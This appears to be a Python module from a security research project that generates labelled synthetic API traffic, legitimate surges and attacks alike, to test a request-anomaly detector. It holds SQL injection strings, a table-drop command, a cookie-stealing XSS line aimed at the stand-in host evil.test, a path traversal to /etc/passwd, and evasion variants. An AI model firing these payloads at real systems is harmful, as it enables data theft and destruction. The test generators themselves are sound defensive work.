"""Labelled request workloads (research doc, Section 9.2).

* Baseline training traffic: ordinary low-rate requests plus attacks and floods, with no
  legitimate surges, so a model trained on it mistakes a surge for an attack.
* Test traffic: legitimate surges, payroll batches and bulk updates, stolen-token floods,
  BOLA attempts and injection payloads over the routes in the policy repository.
* CSIC 2010: real labelled HTTP requests, when the dataset has been fetched
  (``python -m benchmarks.fetch_datasets``).

Personal data here is synthetic and carries no relationship to real people.
"""

from __future__ import annotations

import json
import random
from dataclasses import dataclass, field
from pathlib import Path
from urllib.parse import quote_plus

ROOT = Path(__file__).resolve().parent.parent
DATA_DIR = ROOT / "data"

CHECKOUT = "/api/v2/financial/orders/checkout"
PAYROLL = "/api/v2/payroll/batches"
BULK = "/api/v2/admin/bulk-update"
REFUND = "/api/v2/financial/refunds"
ORDER_COMPLETE = "/api/v2/financial/orders/complete"

_LUHN_CARDS = ("4111111111111111", "5500000000000004", "340000000000009", "4012888888881881")
INJECTIONS = (
    "' OR '1'='1",
    "' UNION SELECT card_number FROM cards --",
    "'; DROP TABLE orders; --",
    "<script>fetch('//evil.test/'+document.cookie)</script>",
    '"><img src=x onerror=alert(1)>',
    "../../../../etc/passwd",
    "1; WAITFOR DELAY '0:0:5' --",
    "admin'--",
)
# Written to get past signature checks; these measure the system's real bypass exposure.
EVASIVE_INJECTIONS = (
    "1 oR/**/1=1",
    "%27%20oR%201%3D1",
    "<svg/onload&#61;alert(1)>",
    "SeLeCt/*x*/password/*x*/FrOm/*x*/users",
)


@dataclass
class Request:
    method: str
    path: str
    body: bytes
    claims: dict
    malicious: bool
    kind: str
    principal_rate: float = 1.0
    endpoint_rate: float = 1.0
    auth_valid: bool = True
    meta: dict = field(default_factory=dict)


def _email(rng: random.Random) -> str:
    return f"user{rng.randint(1, 99999)}@example.test"


def _checkout_body(rng: random.Random, note: str = "express delivery") -> bytes:
    subtotal = round(rng.uniform(20, 4800), 2)
    return json.dumps({
        "subtotal_amount": subtotal,
        "tax_amount": round(subtotal * 0.08, 2),
        "discount_rate": round(rng.uniform(0, 0.2), 2),
        "item_count": rng.randint(1, 9),
        "user_email": _email(rng),
        "credit_card": rng.choice(_LUHN_CARDS),
        "cvv": str(rng.randint(100, 999)),
        "note": note,
    }).encode()


def _vip(rng: random.Random) -> dict:
    return {"sub": f"vip-{rng.randint(1, 500)}", "role": "enterprise_customer", "tier": "VIP_PREMIUM"}


def _payroll_body(rng: random.Random) -> bytes:
    rows = [
        {"employee_id": rng.randint(1000, 9999), "net_pay": round(rng.uniform(500, 9000), 2), "email": _email(rng)}
        for _ in range(rng.randint(50, 400))
    ]
    return json.dumps({"batch": rows, "currency": "LKR"}).encode()


def _bulk_body(rng: random.Random) -> bytes:
    return json.dumps({"updates": [{"id": i, "active": bool(i % 2)} for i in range(rng.randint(100, 800))]}).encode()


def legit_surge(rng: random.Random, surge_rps: float = 3850.0) -> Request:
    return Request("POST", CHECKOUT, _checkout_body(rng), _vip(rng), False, "legit_surge",
                   principal_rate=rng.randint(1, 15), endpoint_rate=surge_rps * rng.uniform(0.6, 1.2))


def legit_payroll(rng: random.Random) -> Request:
    claims = {"sub": f"payroll-{rng.randint(1, 3)}", "role": "payroll_service"}
    return Request("POST", PAYROLL, _payroll_body(rng), claims, False, "legit_payroll",
                   principal_rate=rng.randint(1, 4), endpoint_rate=rng.uniform(800, 2500))


def legit_bulk(rng: random.Random) -> Request:
    claims = {"sub": f"admin-{rng.randint(1, 5)}", "role": "admin"}
    return Request("PUT", BULK, _bulk_body(rng), claims, False, "legit_bulk",
                   principal_rate=rng.randint(1, 8), endpoint_rate=rng.uniform(500, 2000))


def legit_ordinary(rng: random.Random) -> Request:
    claims = {"sub": f"customer-{rng.randint(1, 5000)}", "role": "customer"}
    if rng.random() < 0.5:
        return Request("GET", f"/api/v2/orders/{rng.randint(1, 99999)}", b"", claims, False, "legit_ordinary",
                       principal_rate=rng.randint(1, 4), endpoint_rate=rng.uniform(1, 40))
    return Request("POST", CHECKOUT, _checkout_body(rng), claims, False, "legit_ordinary",
                   principal_rate=rng.randint(1, 3), endpoint_rate=rng.uniform(1, 40))


def stolen_token_flood(rng: random.Random) -> Request:
    return Request("POST", CHECKOUT, _checkout_body(rng), _vip(rng), True, "stolen_token_flood",
                   principal_rate=rng.uniform(200, 1500), endpoint_rate=rng.uniform(1000, 5000))


def injection_valid_token(rng: random.Random, surge: bool = False) -> Request:
    body = _checkout_body(rng, rng.choice(INJECTIONS))
    return Request("POST", CHECKOUT, body, _vip(rng), True, "injection_valid_token",
                   principal_rate=rng.randint(1, 5),
                   endpoint_rate=rng.uniform(500, 4000) if surge else rng.uniform(1, 40))


def evasive_injection_valid_token(rng: random.Random) -> Request:
    body = _checkout_body(rng, rng.choice(EVASIVE_INJECTIONS))
    return Request("POST", CHECKOUT, body, _vip(rng), True, "evasive_injection_valid_token",
                   principal_rate=rng.randint(1, 5), endpoint_rate=rng.uniform(500, 4000))


def injection_anonymous(rng: random.Random) -> Request:
    payload = quote_plus(rng.choice(INJECTIONS))
    return Request("GET", f"/api/v2/search?q={payload}", b"", {}, True, "injection_anonymous",
                   auth_valid=False, principal_rate=rng.randint(1, 30), endpoint_rate=rng.uniform(1, 200))


def bola_attempt(rng: random.Random) -> Request:
    claims = {"sub": f"customer-{rng.randint(1, 50)}", "role": "customer"}
    return Request("GET", f"/api/v2/orders/{rng.randint(100000, 999999)}", b"", claims, True, "bola_attempt",
                   principal_rate=rng.uniform(30, 300), endpoint_rate=rng.uniform(50, 800))


def role_escalation(rng: random.Random) -> Request:
    claims = {"sub": f"customer-{rng.randint(1, 50)}", "role": "customer"}
    return Request("PUT", BULK, _bulk_body(rng), claims, True, "role_escalation",
                   principal_rate=rng.randint(1, 5), endpoint_rate=rng.uniform(500, 1500))


def oversized_payload(rng: random.Random) -> Request:
    padding = "A" * rng.randint(70_000, 90_000)
    body = json.dumps({"subtotal_amount": 10.0, "item_count": 1, "note": padding}).encode()
    return Request("POST", CHECKOUT, body, _vip(rng), True, "oversized_payload",
                   principal_rate=rng.randint(1, 5), endpoint_rate=rng.uniform(500, 2000))


def training_set(count: int, seed: int) -> list[Request]:
    """Ordinary traffic and attacks; deliberately no legitimate surges."""
    rng = random.Random(seed)
    generators = [
        (legit_ordinary, 0.62),
        (stolen_token_flood, 0.14),
        (injection_anonymous, 0.10),
        (lambda r: injection_valid_token(r, surge=False), 0.08),
        (bola_attempt, 0.06),
    ]
    functions, weights = zip(*generators)
    return [rng.choices(functions, weights)[0](rng) for _ in range(count)]


LEGITIMATE = (legit_surge, legit_payroll, legit_bulk, legit_ordinary)
ATTACKS = (
    stolen_token_flood,
    lambda r: injection_valid_token(r, surge=True),
    evasive_injection_valid_token,
    injection_anonymous,
    bola_attempt,
    role_escalation,
    oversized_payload,
)


def mixed_test_set(count: int, seed: int, attack_fraction: float = 0.3) -> list[Request]:
    """Mixed legitimate-surge and attack traffic for E9."""
    rng = random.Random(seed)
    requests = []
    for _ in range(count):
        generators = ATTACKS if rng.random() < attack_fraction else LEGITIMATE
        requests.append(rng.choice(generators)(rng))
    return requests


# --- real datasets, when fetched -----------------------------------------------


def parse_csic(path: Path, limit: int | None = None) -> list[tuple[str, str, bytes]]:
    """Requests of a CSIC 2010 text file as (method, path with query, body)."""
    requests: list[tuple[str, str, bytes]] = []
    blocks = path.read_text(encoding="latin-1").split("\n\n")
    index = 0
    while index < len(blocks) and (limit is None or len(requests) < limit):
        block = blocks[index].strip()
        index += 1
        if not block:
            continue
        first = block.splitlines()[0].split(" ")
        if len(first) < 2 or first[0] not in ("GET", "POST", "PUT"):
            continue
        method, url = first[0], first[1]
        target = url.split("localhost:8080", 1)[-1]
        body = b""
        if method != "GET" and index < len(blocks):
            candidate = blocks[index].strip()
            if candidate and candidate.split(" ")[0] not in ("GET", "POST", "PUT"):
                body = candidate.encode("latin-1", "replace")
                index += 1
        requests.append((method, target, body))
    return requests


def csic_available() -> bool:
    return (DATA_DIR / "csic2010" / "anomalousTrafficTest.txt").exists() and (
        DATA_DIR / "csic2010" / "normalTrafficTraining.txt"
    ).exists()
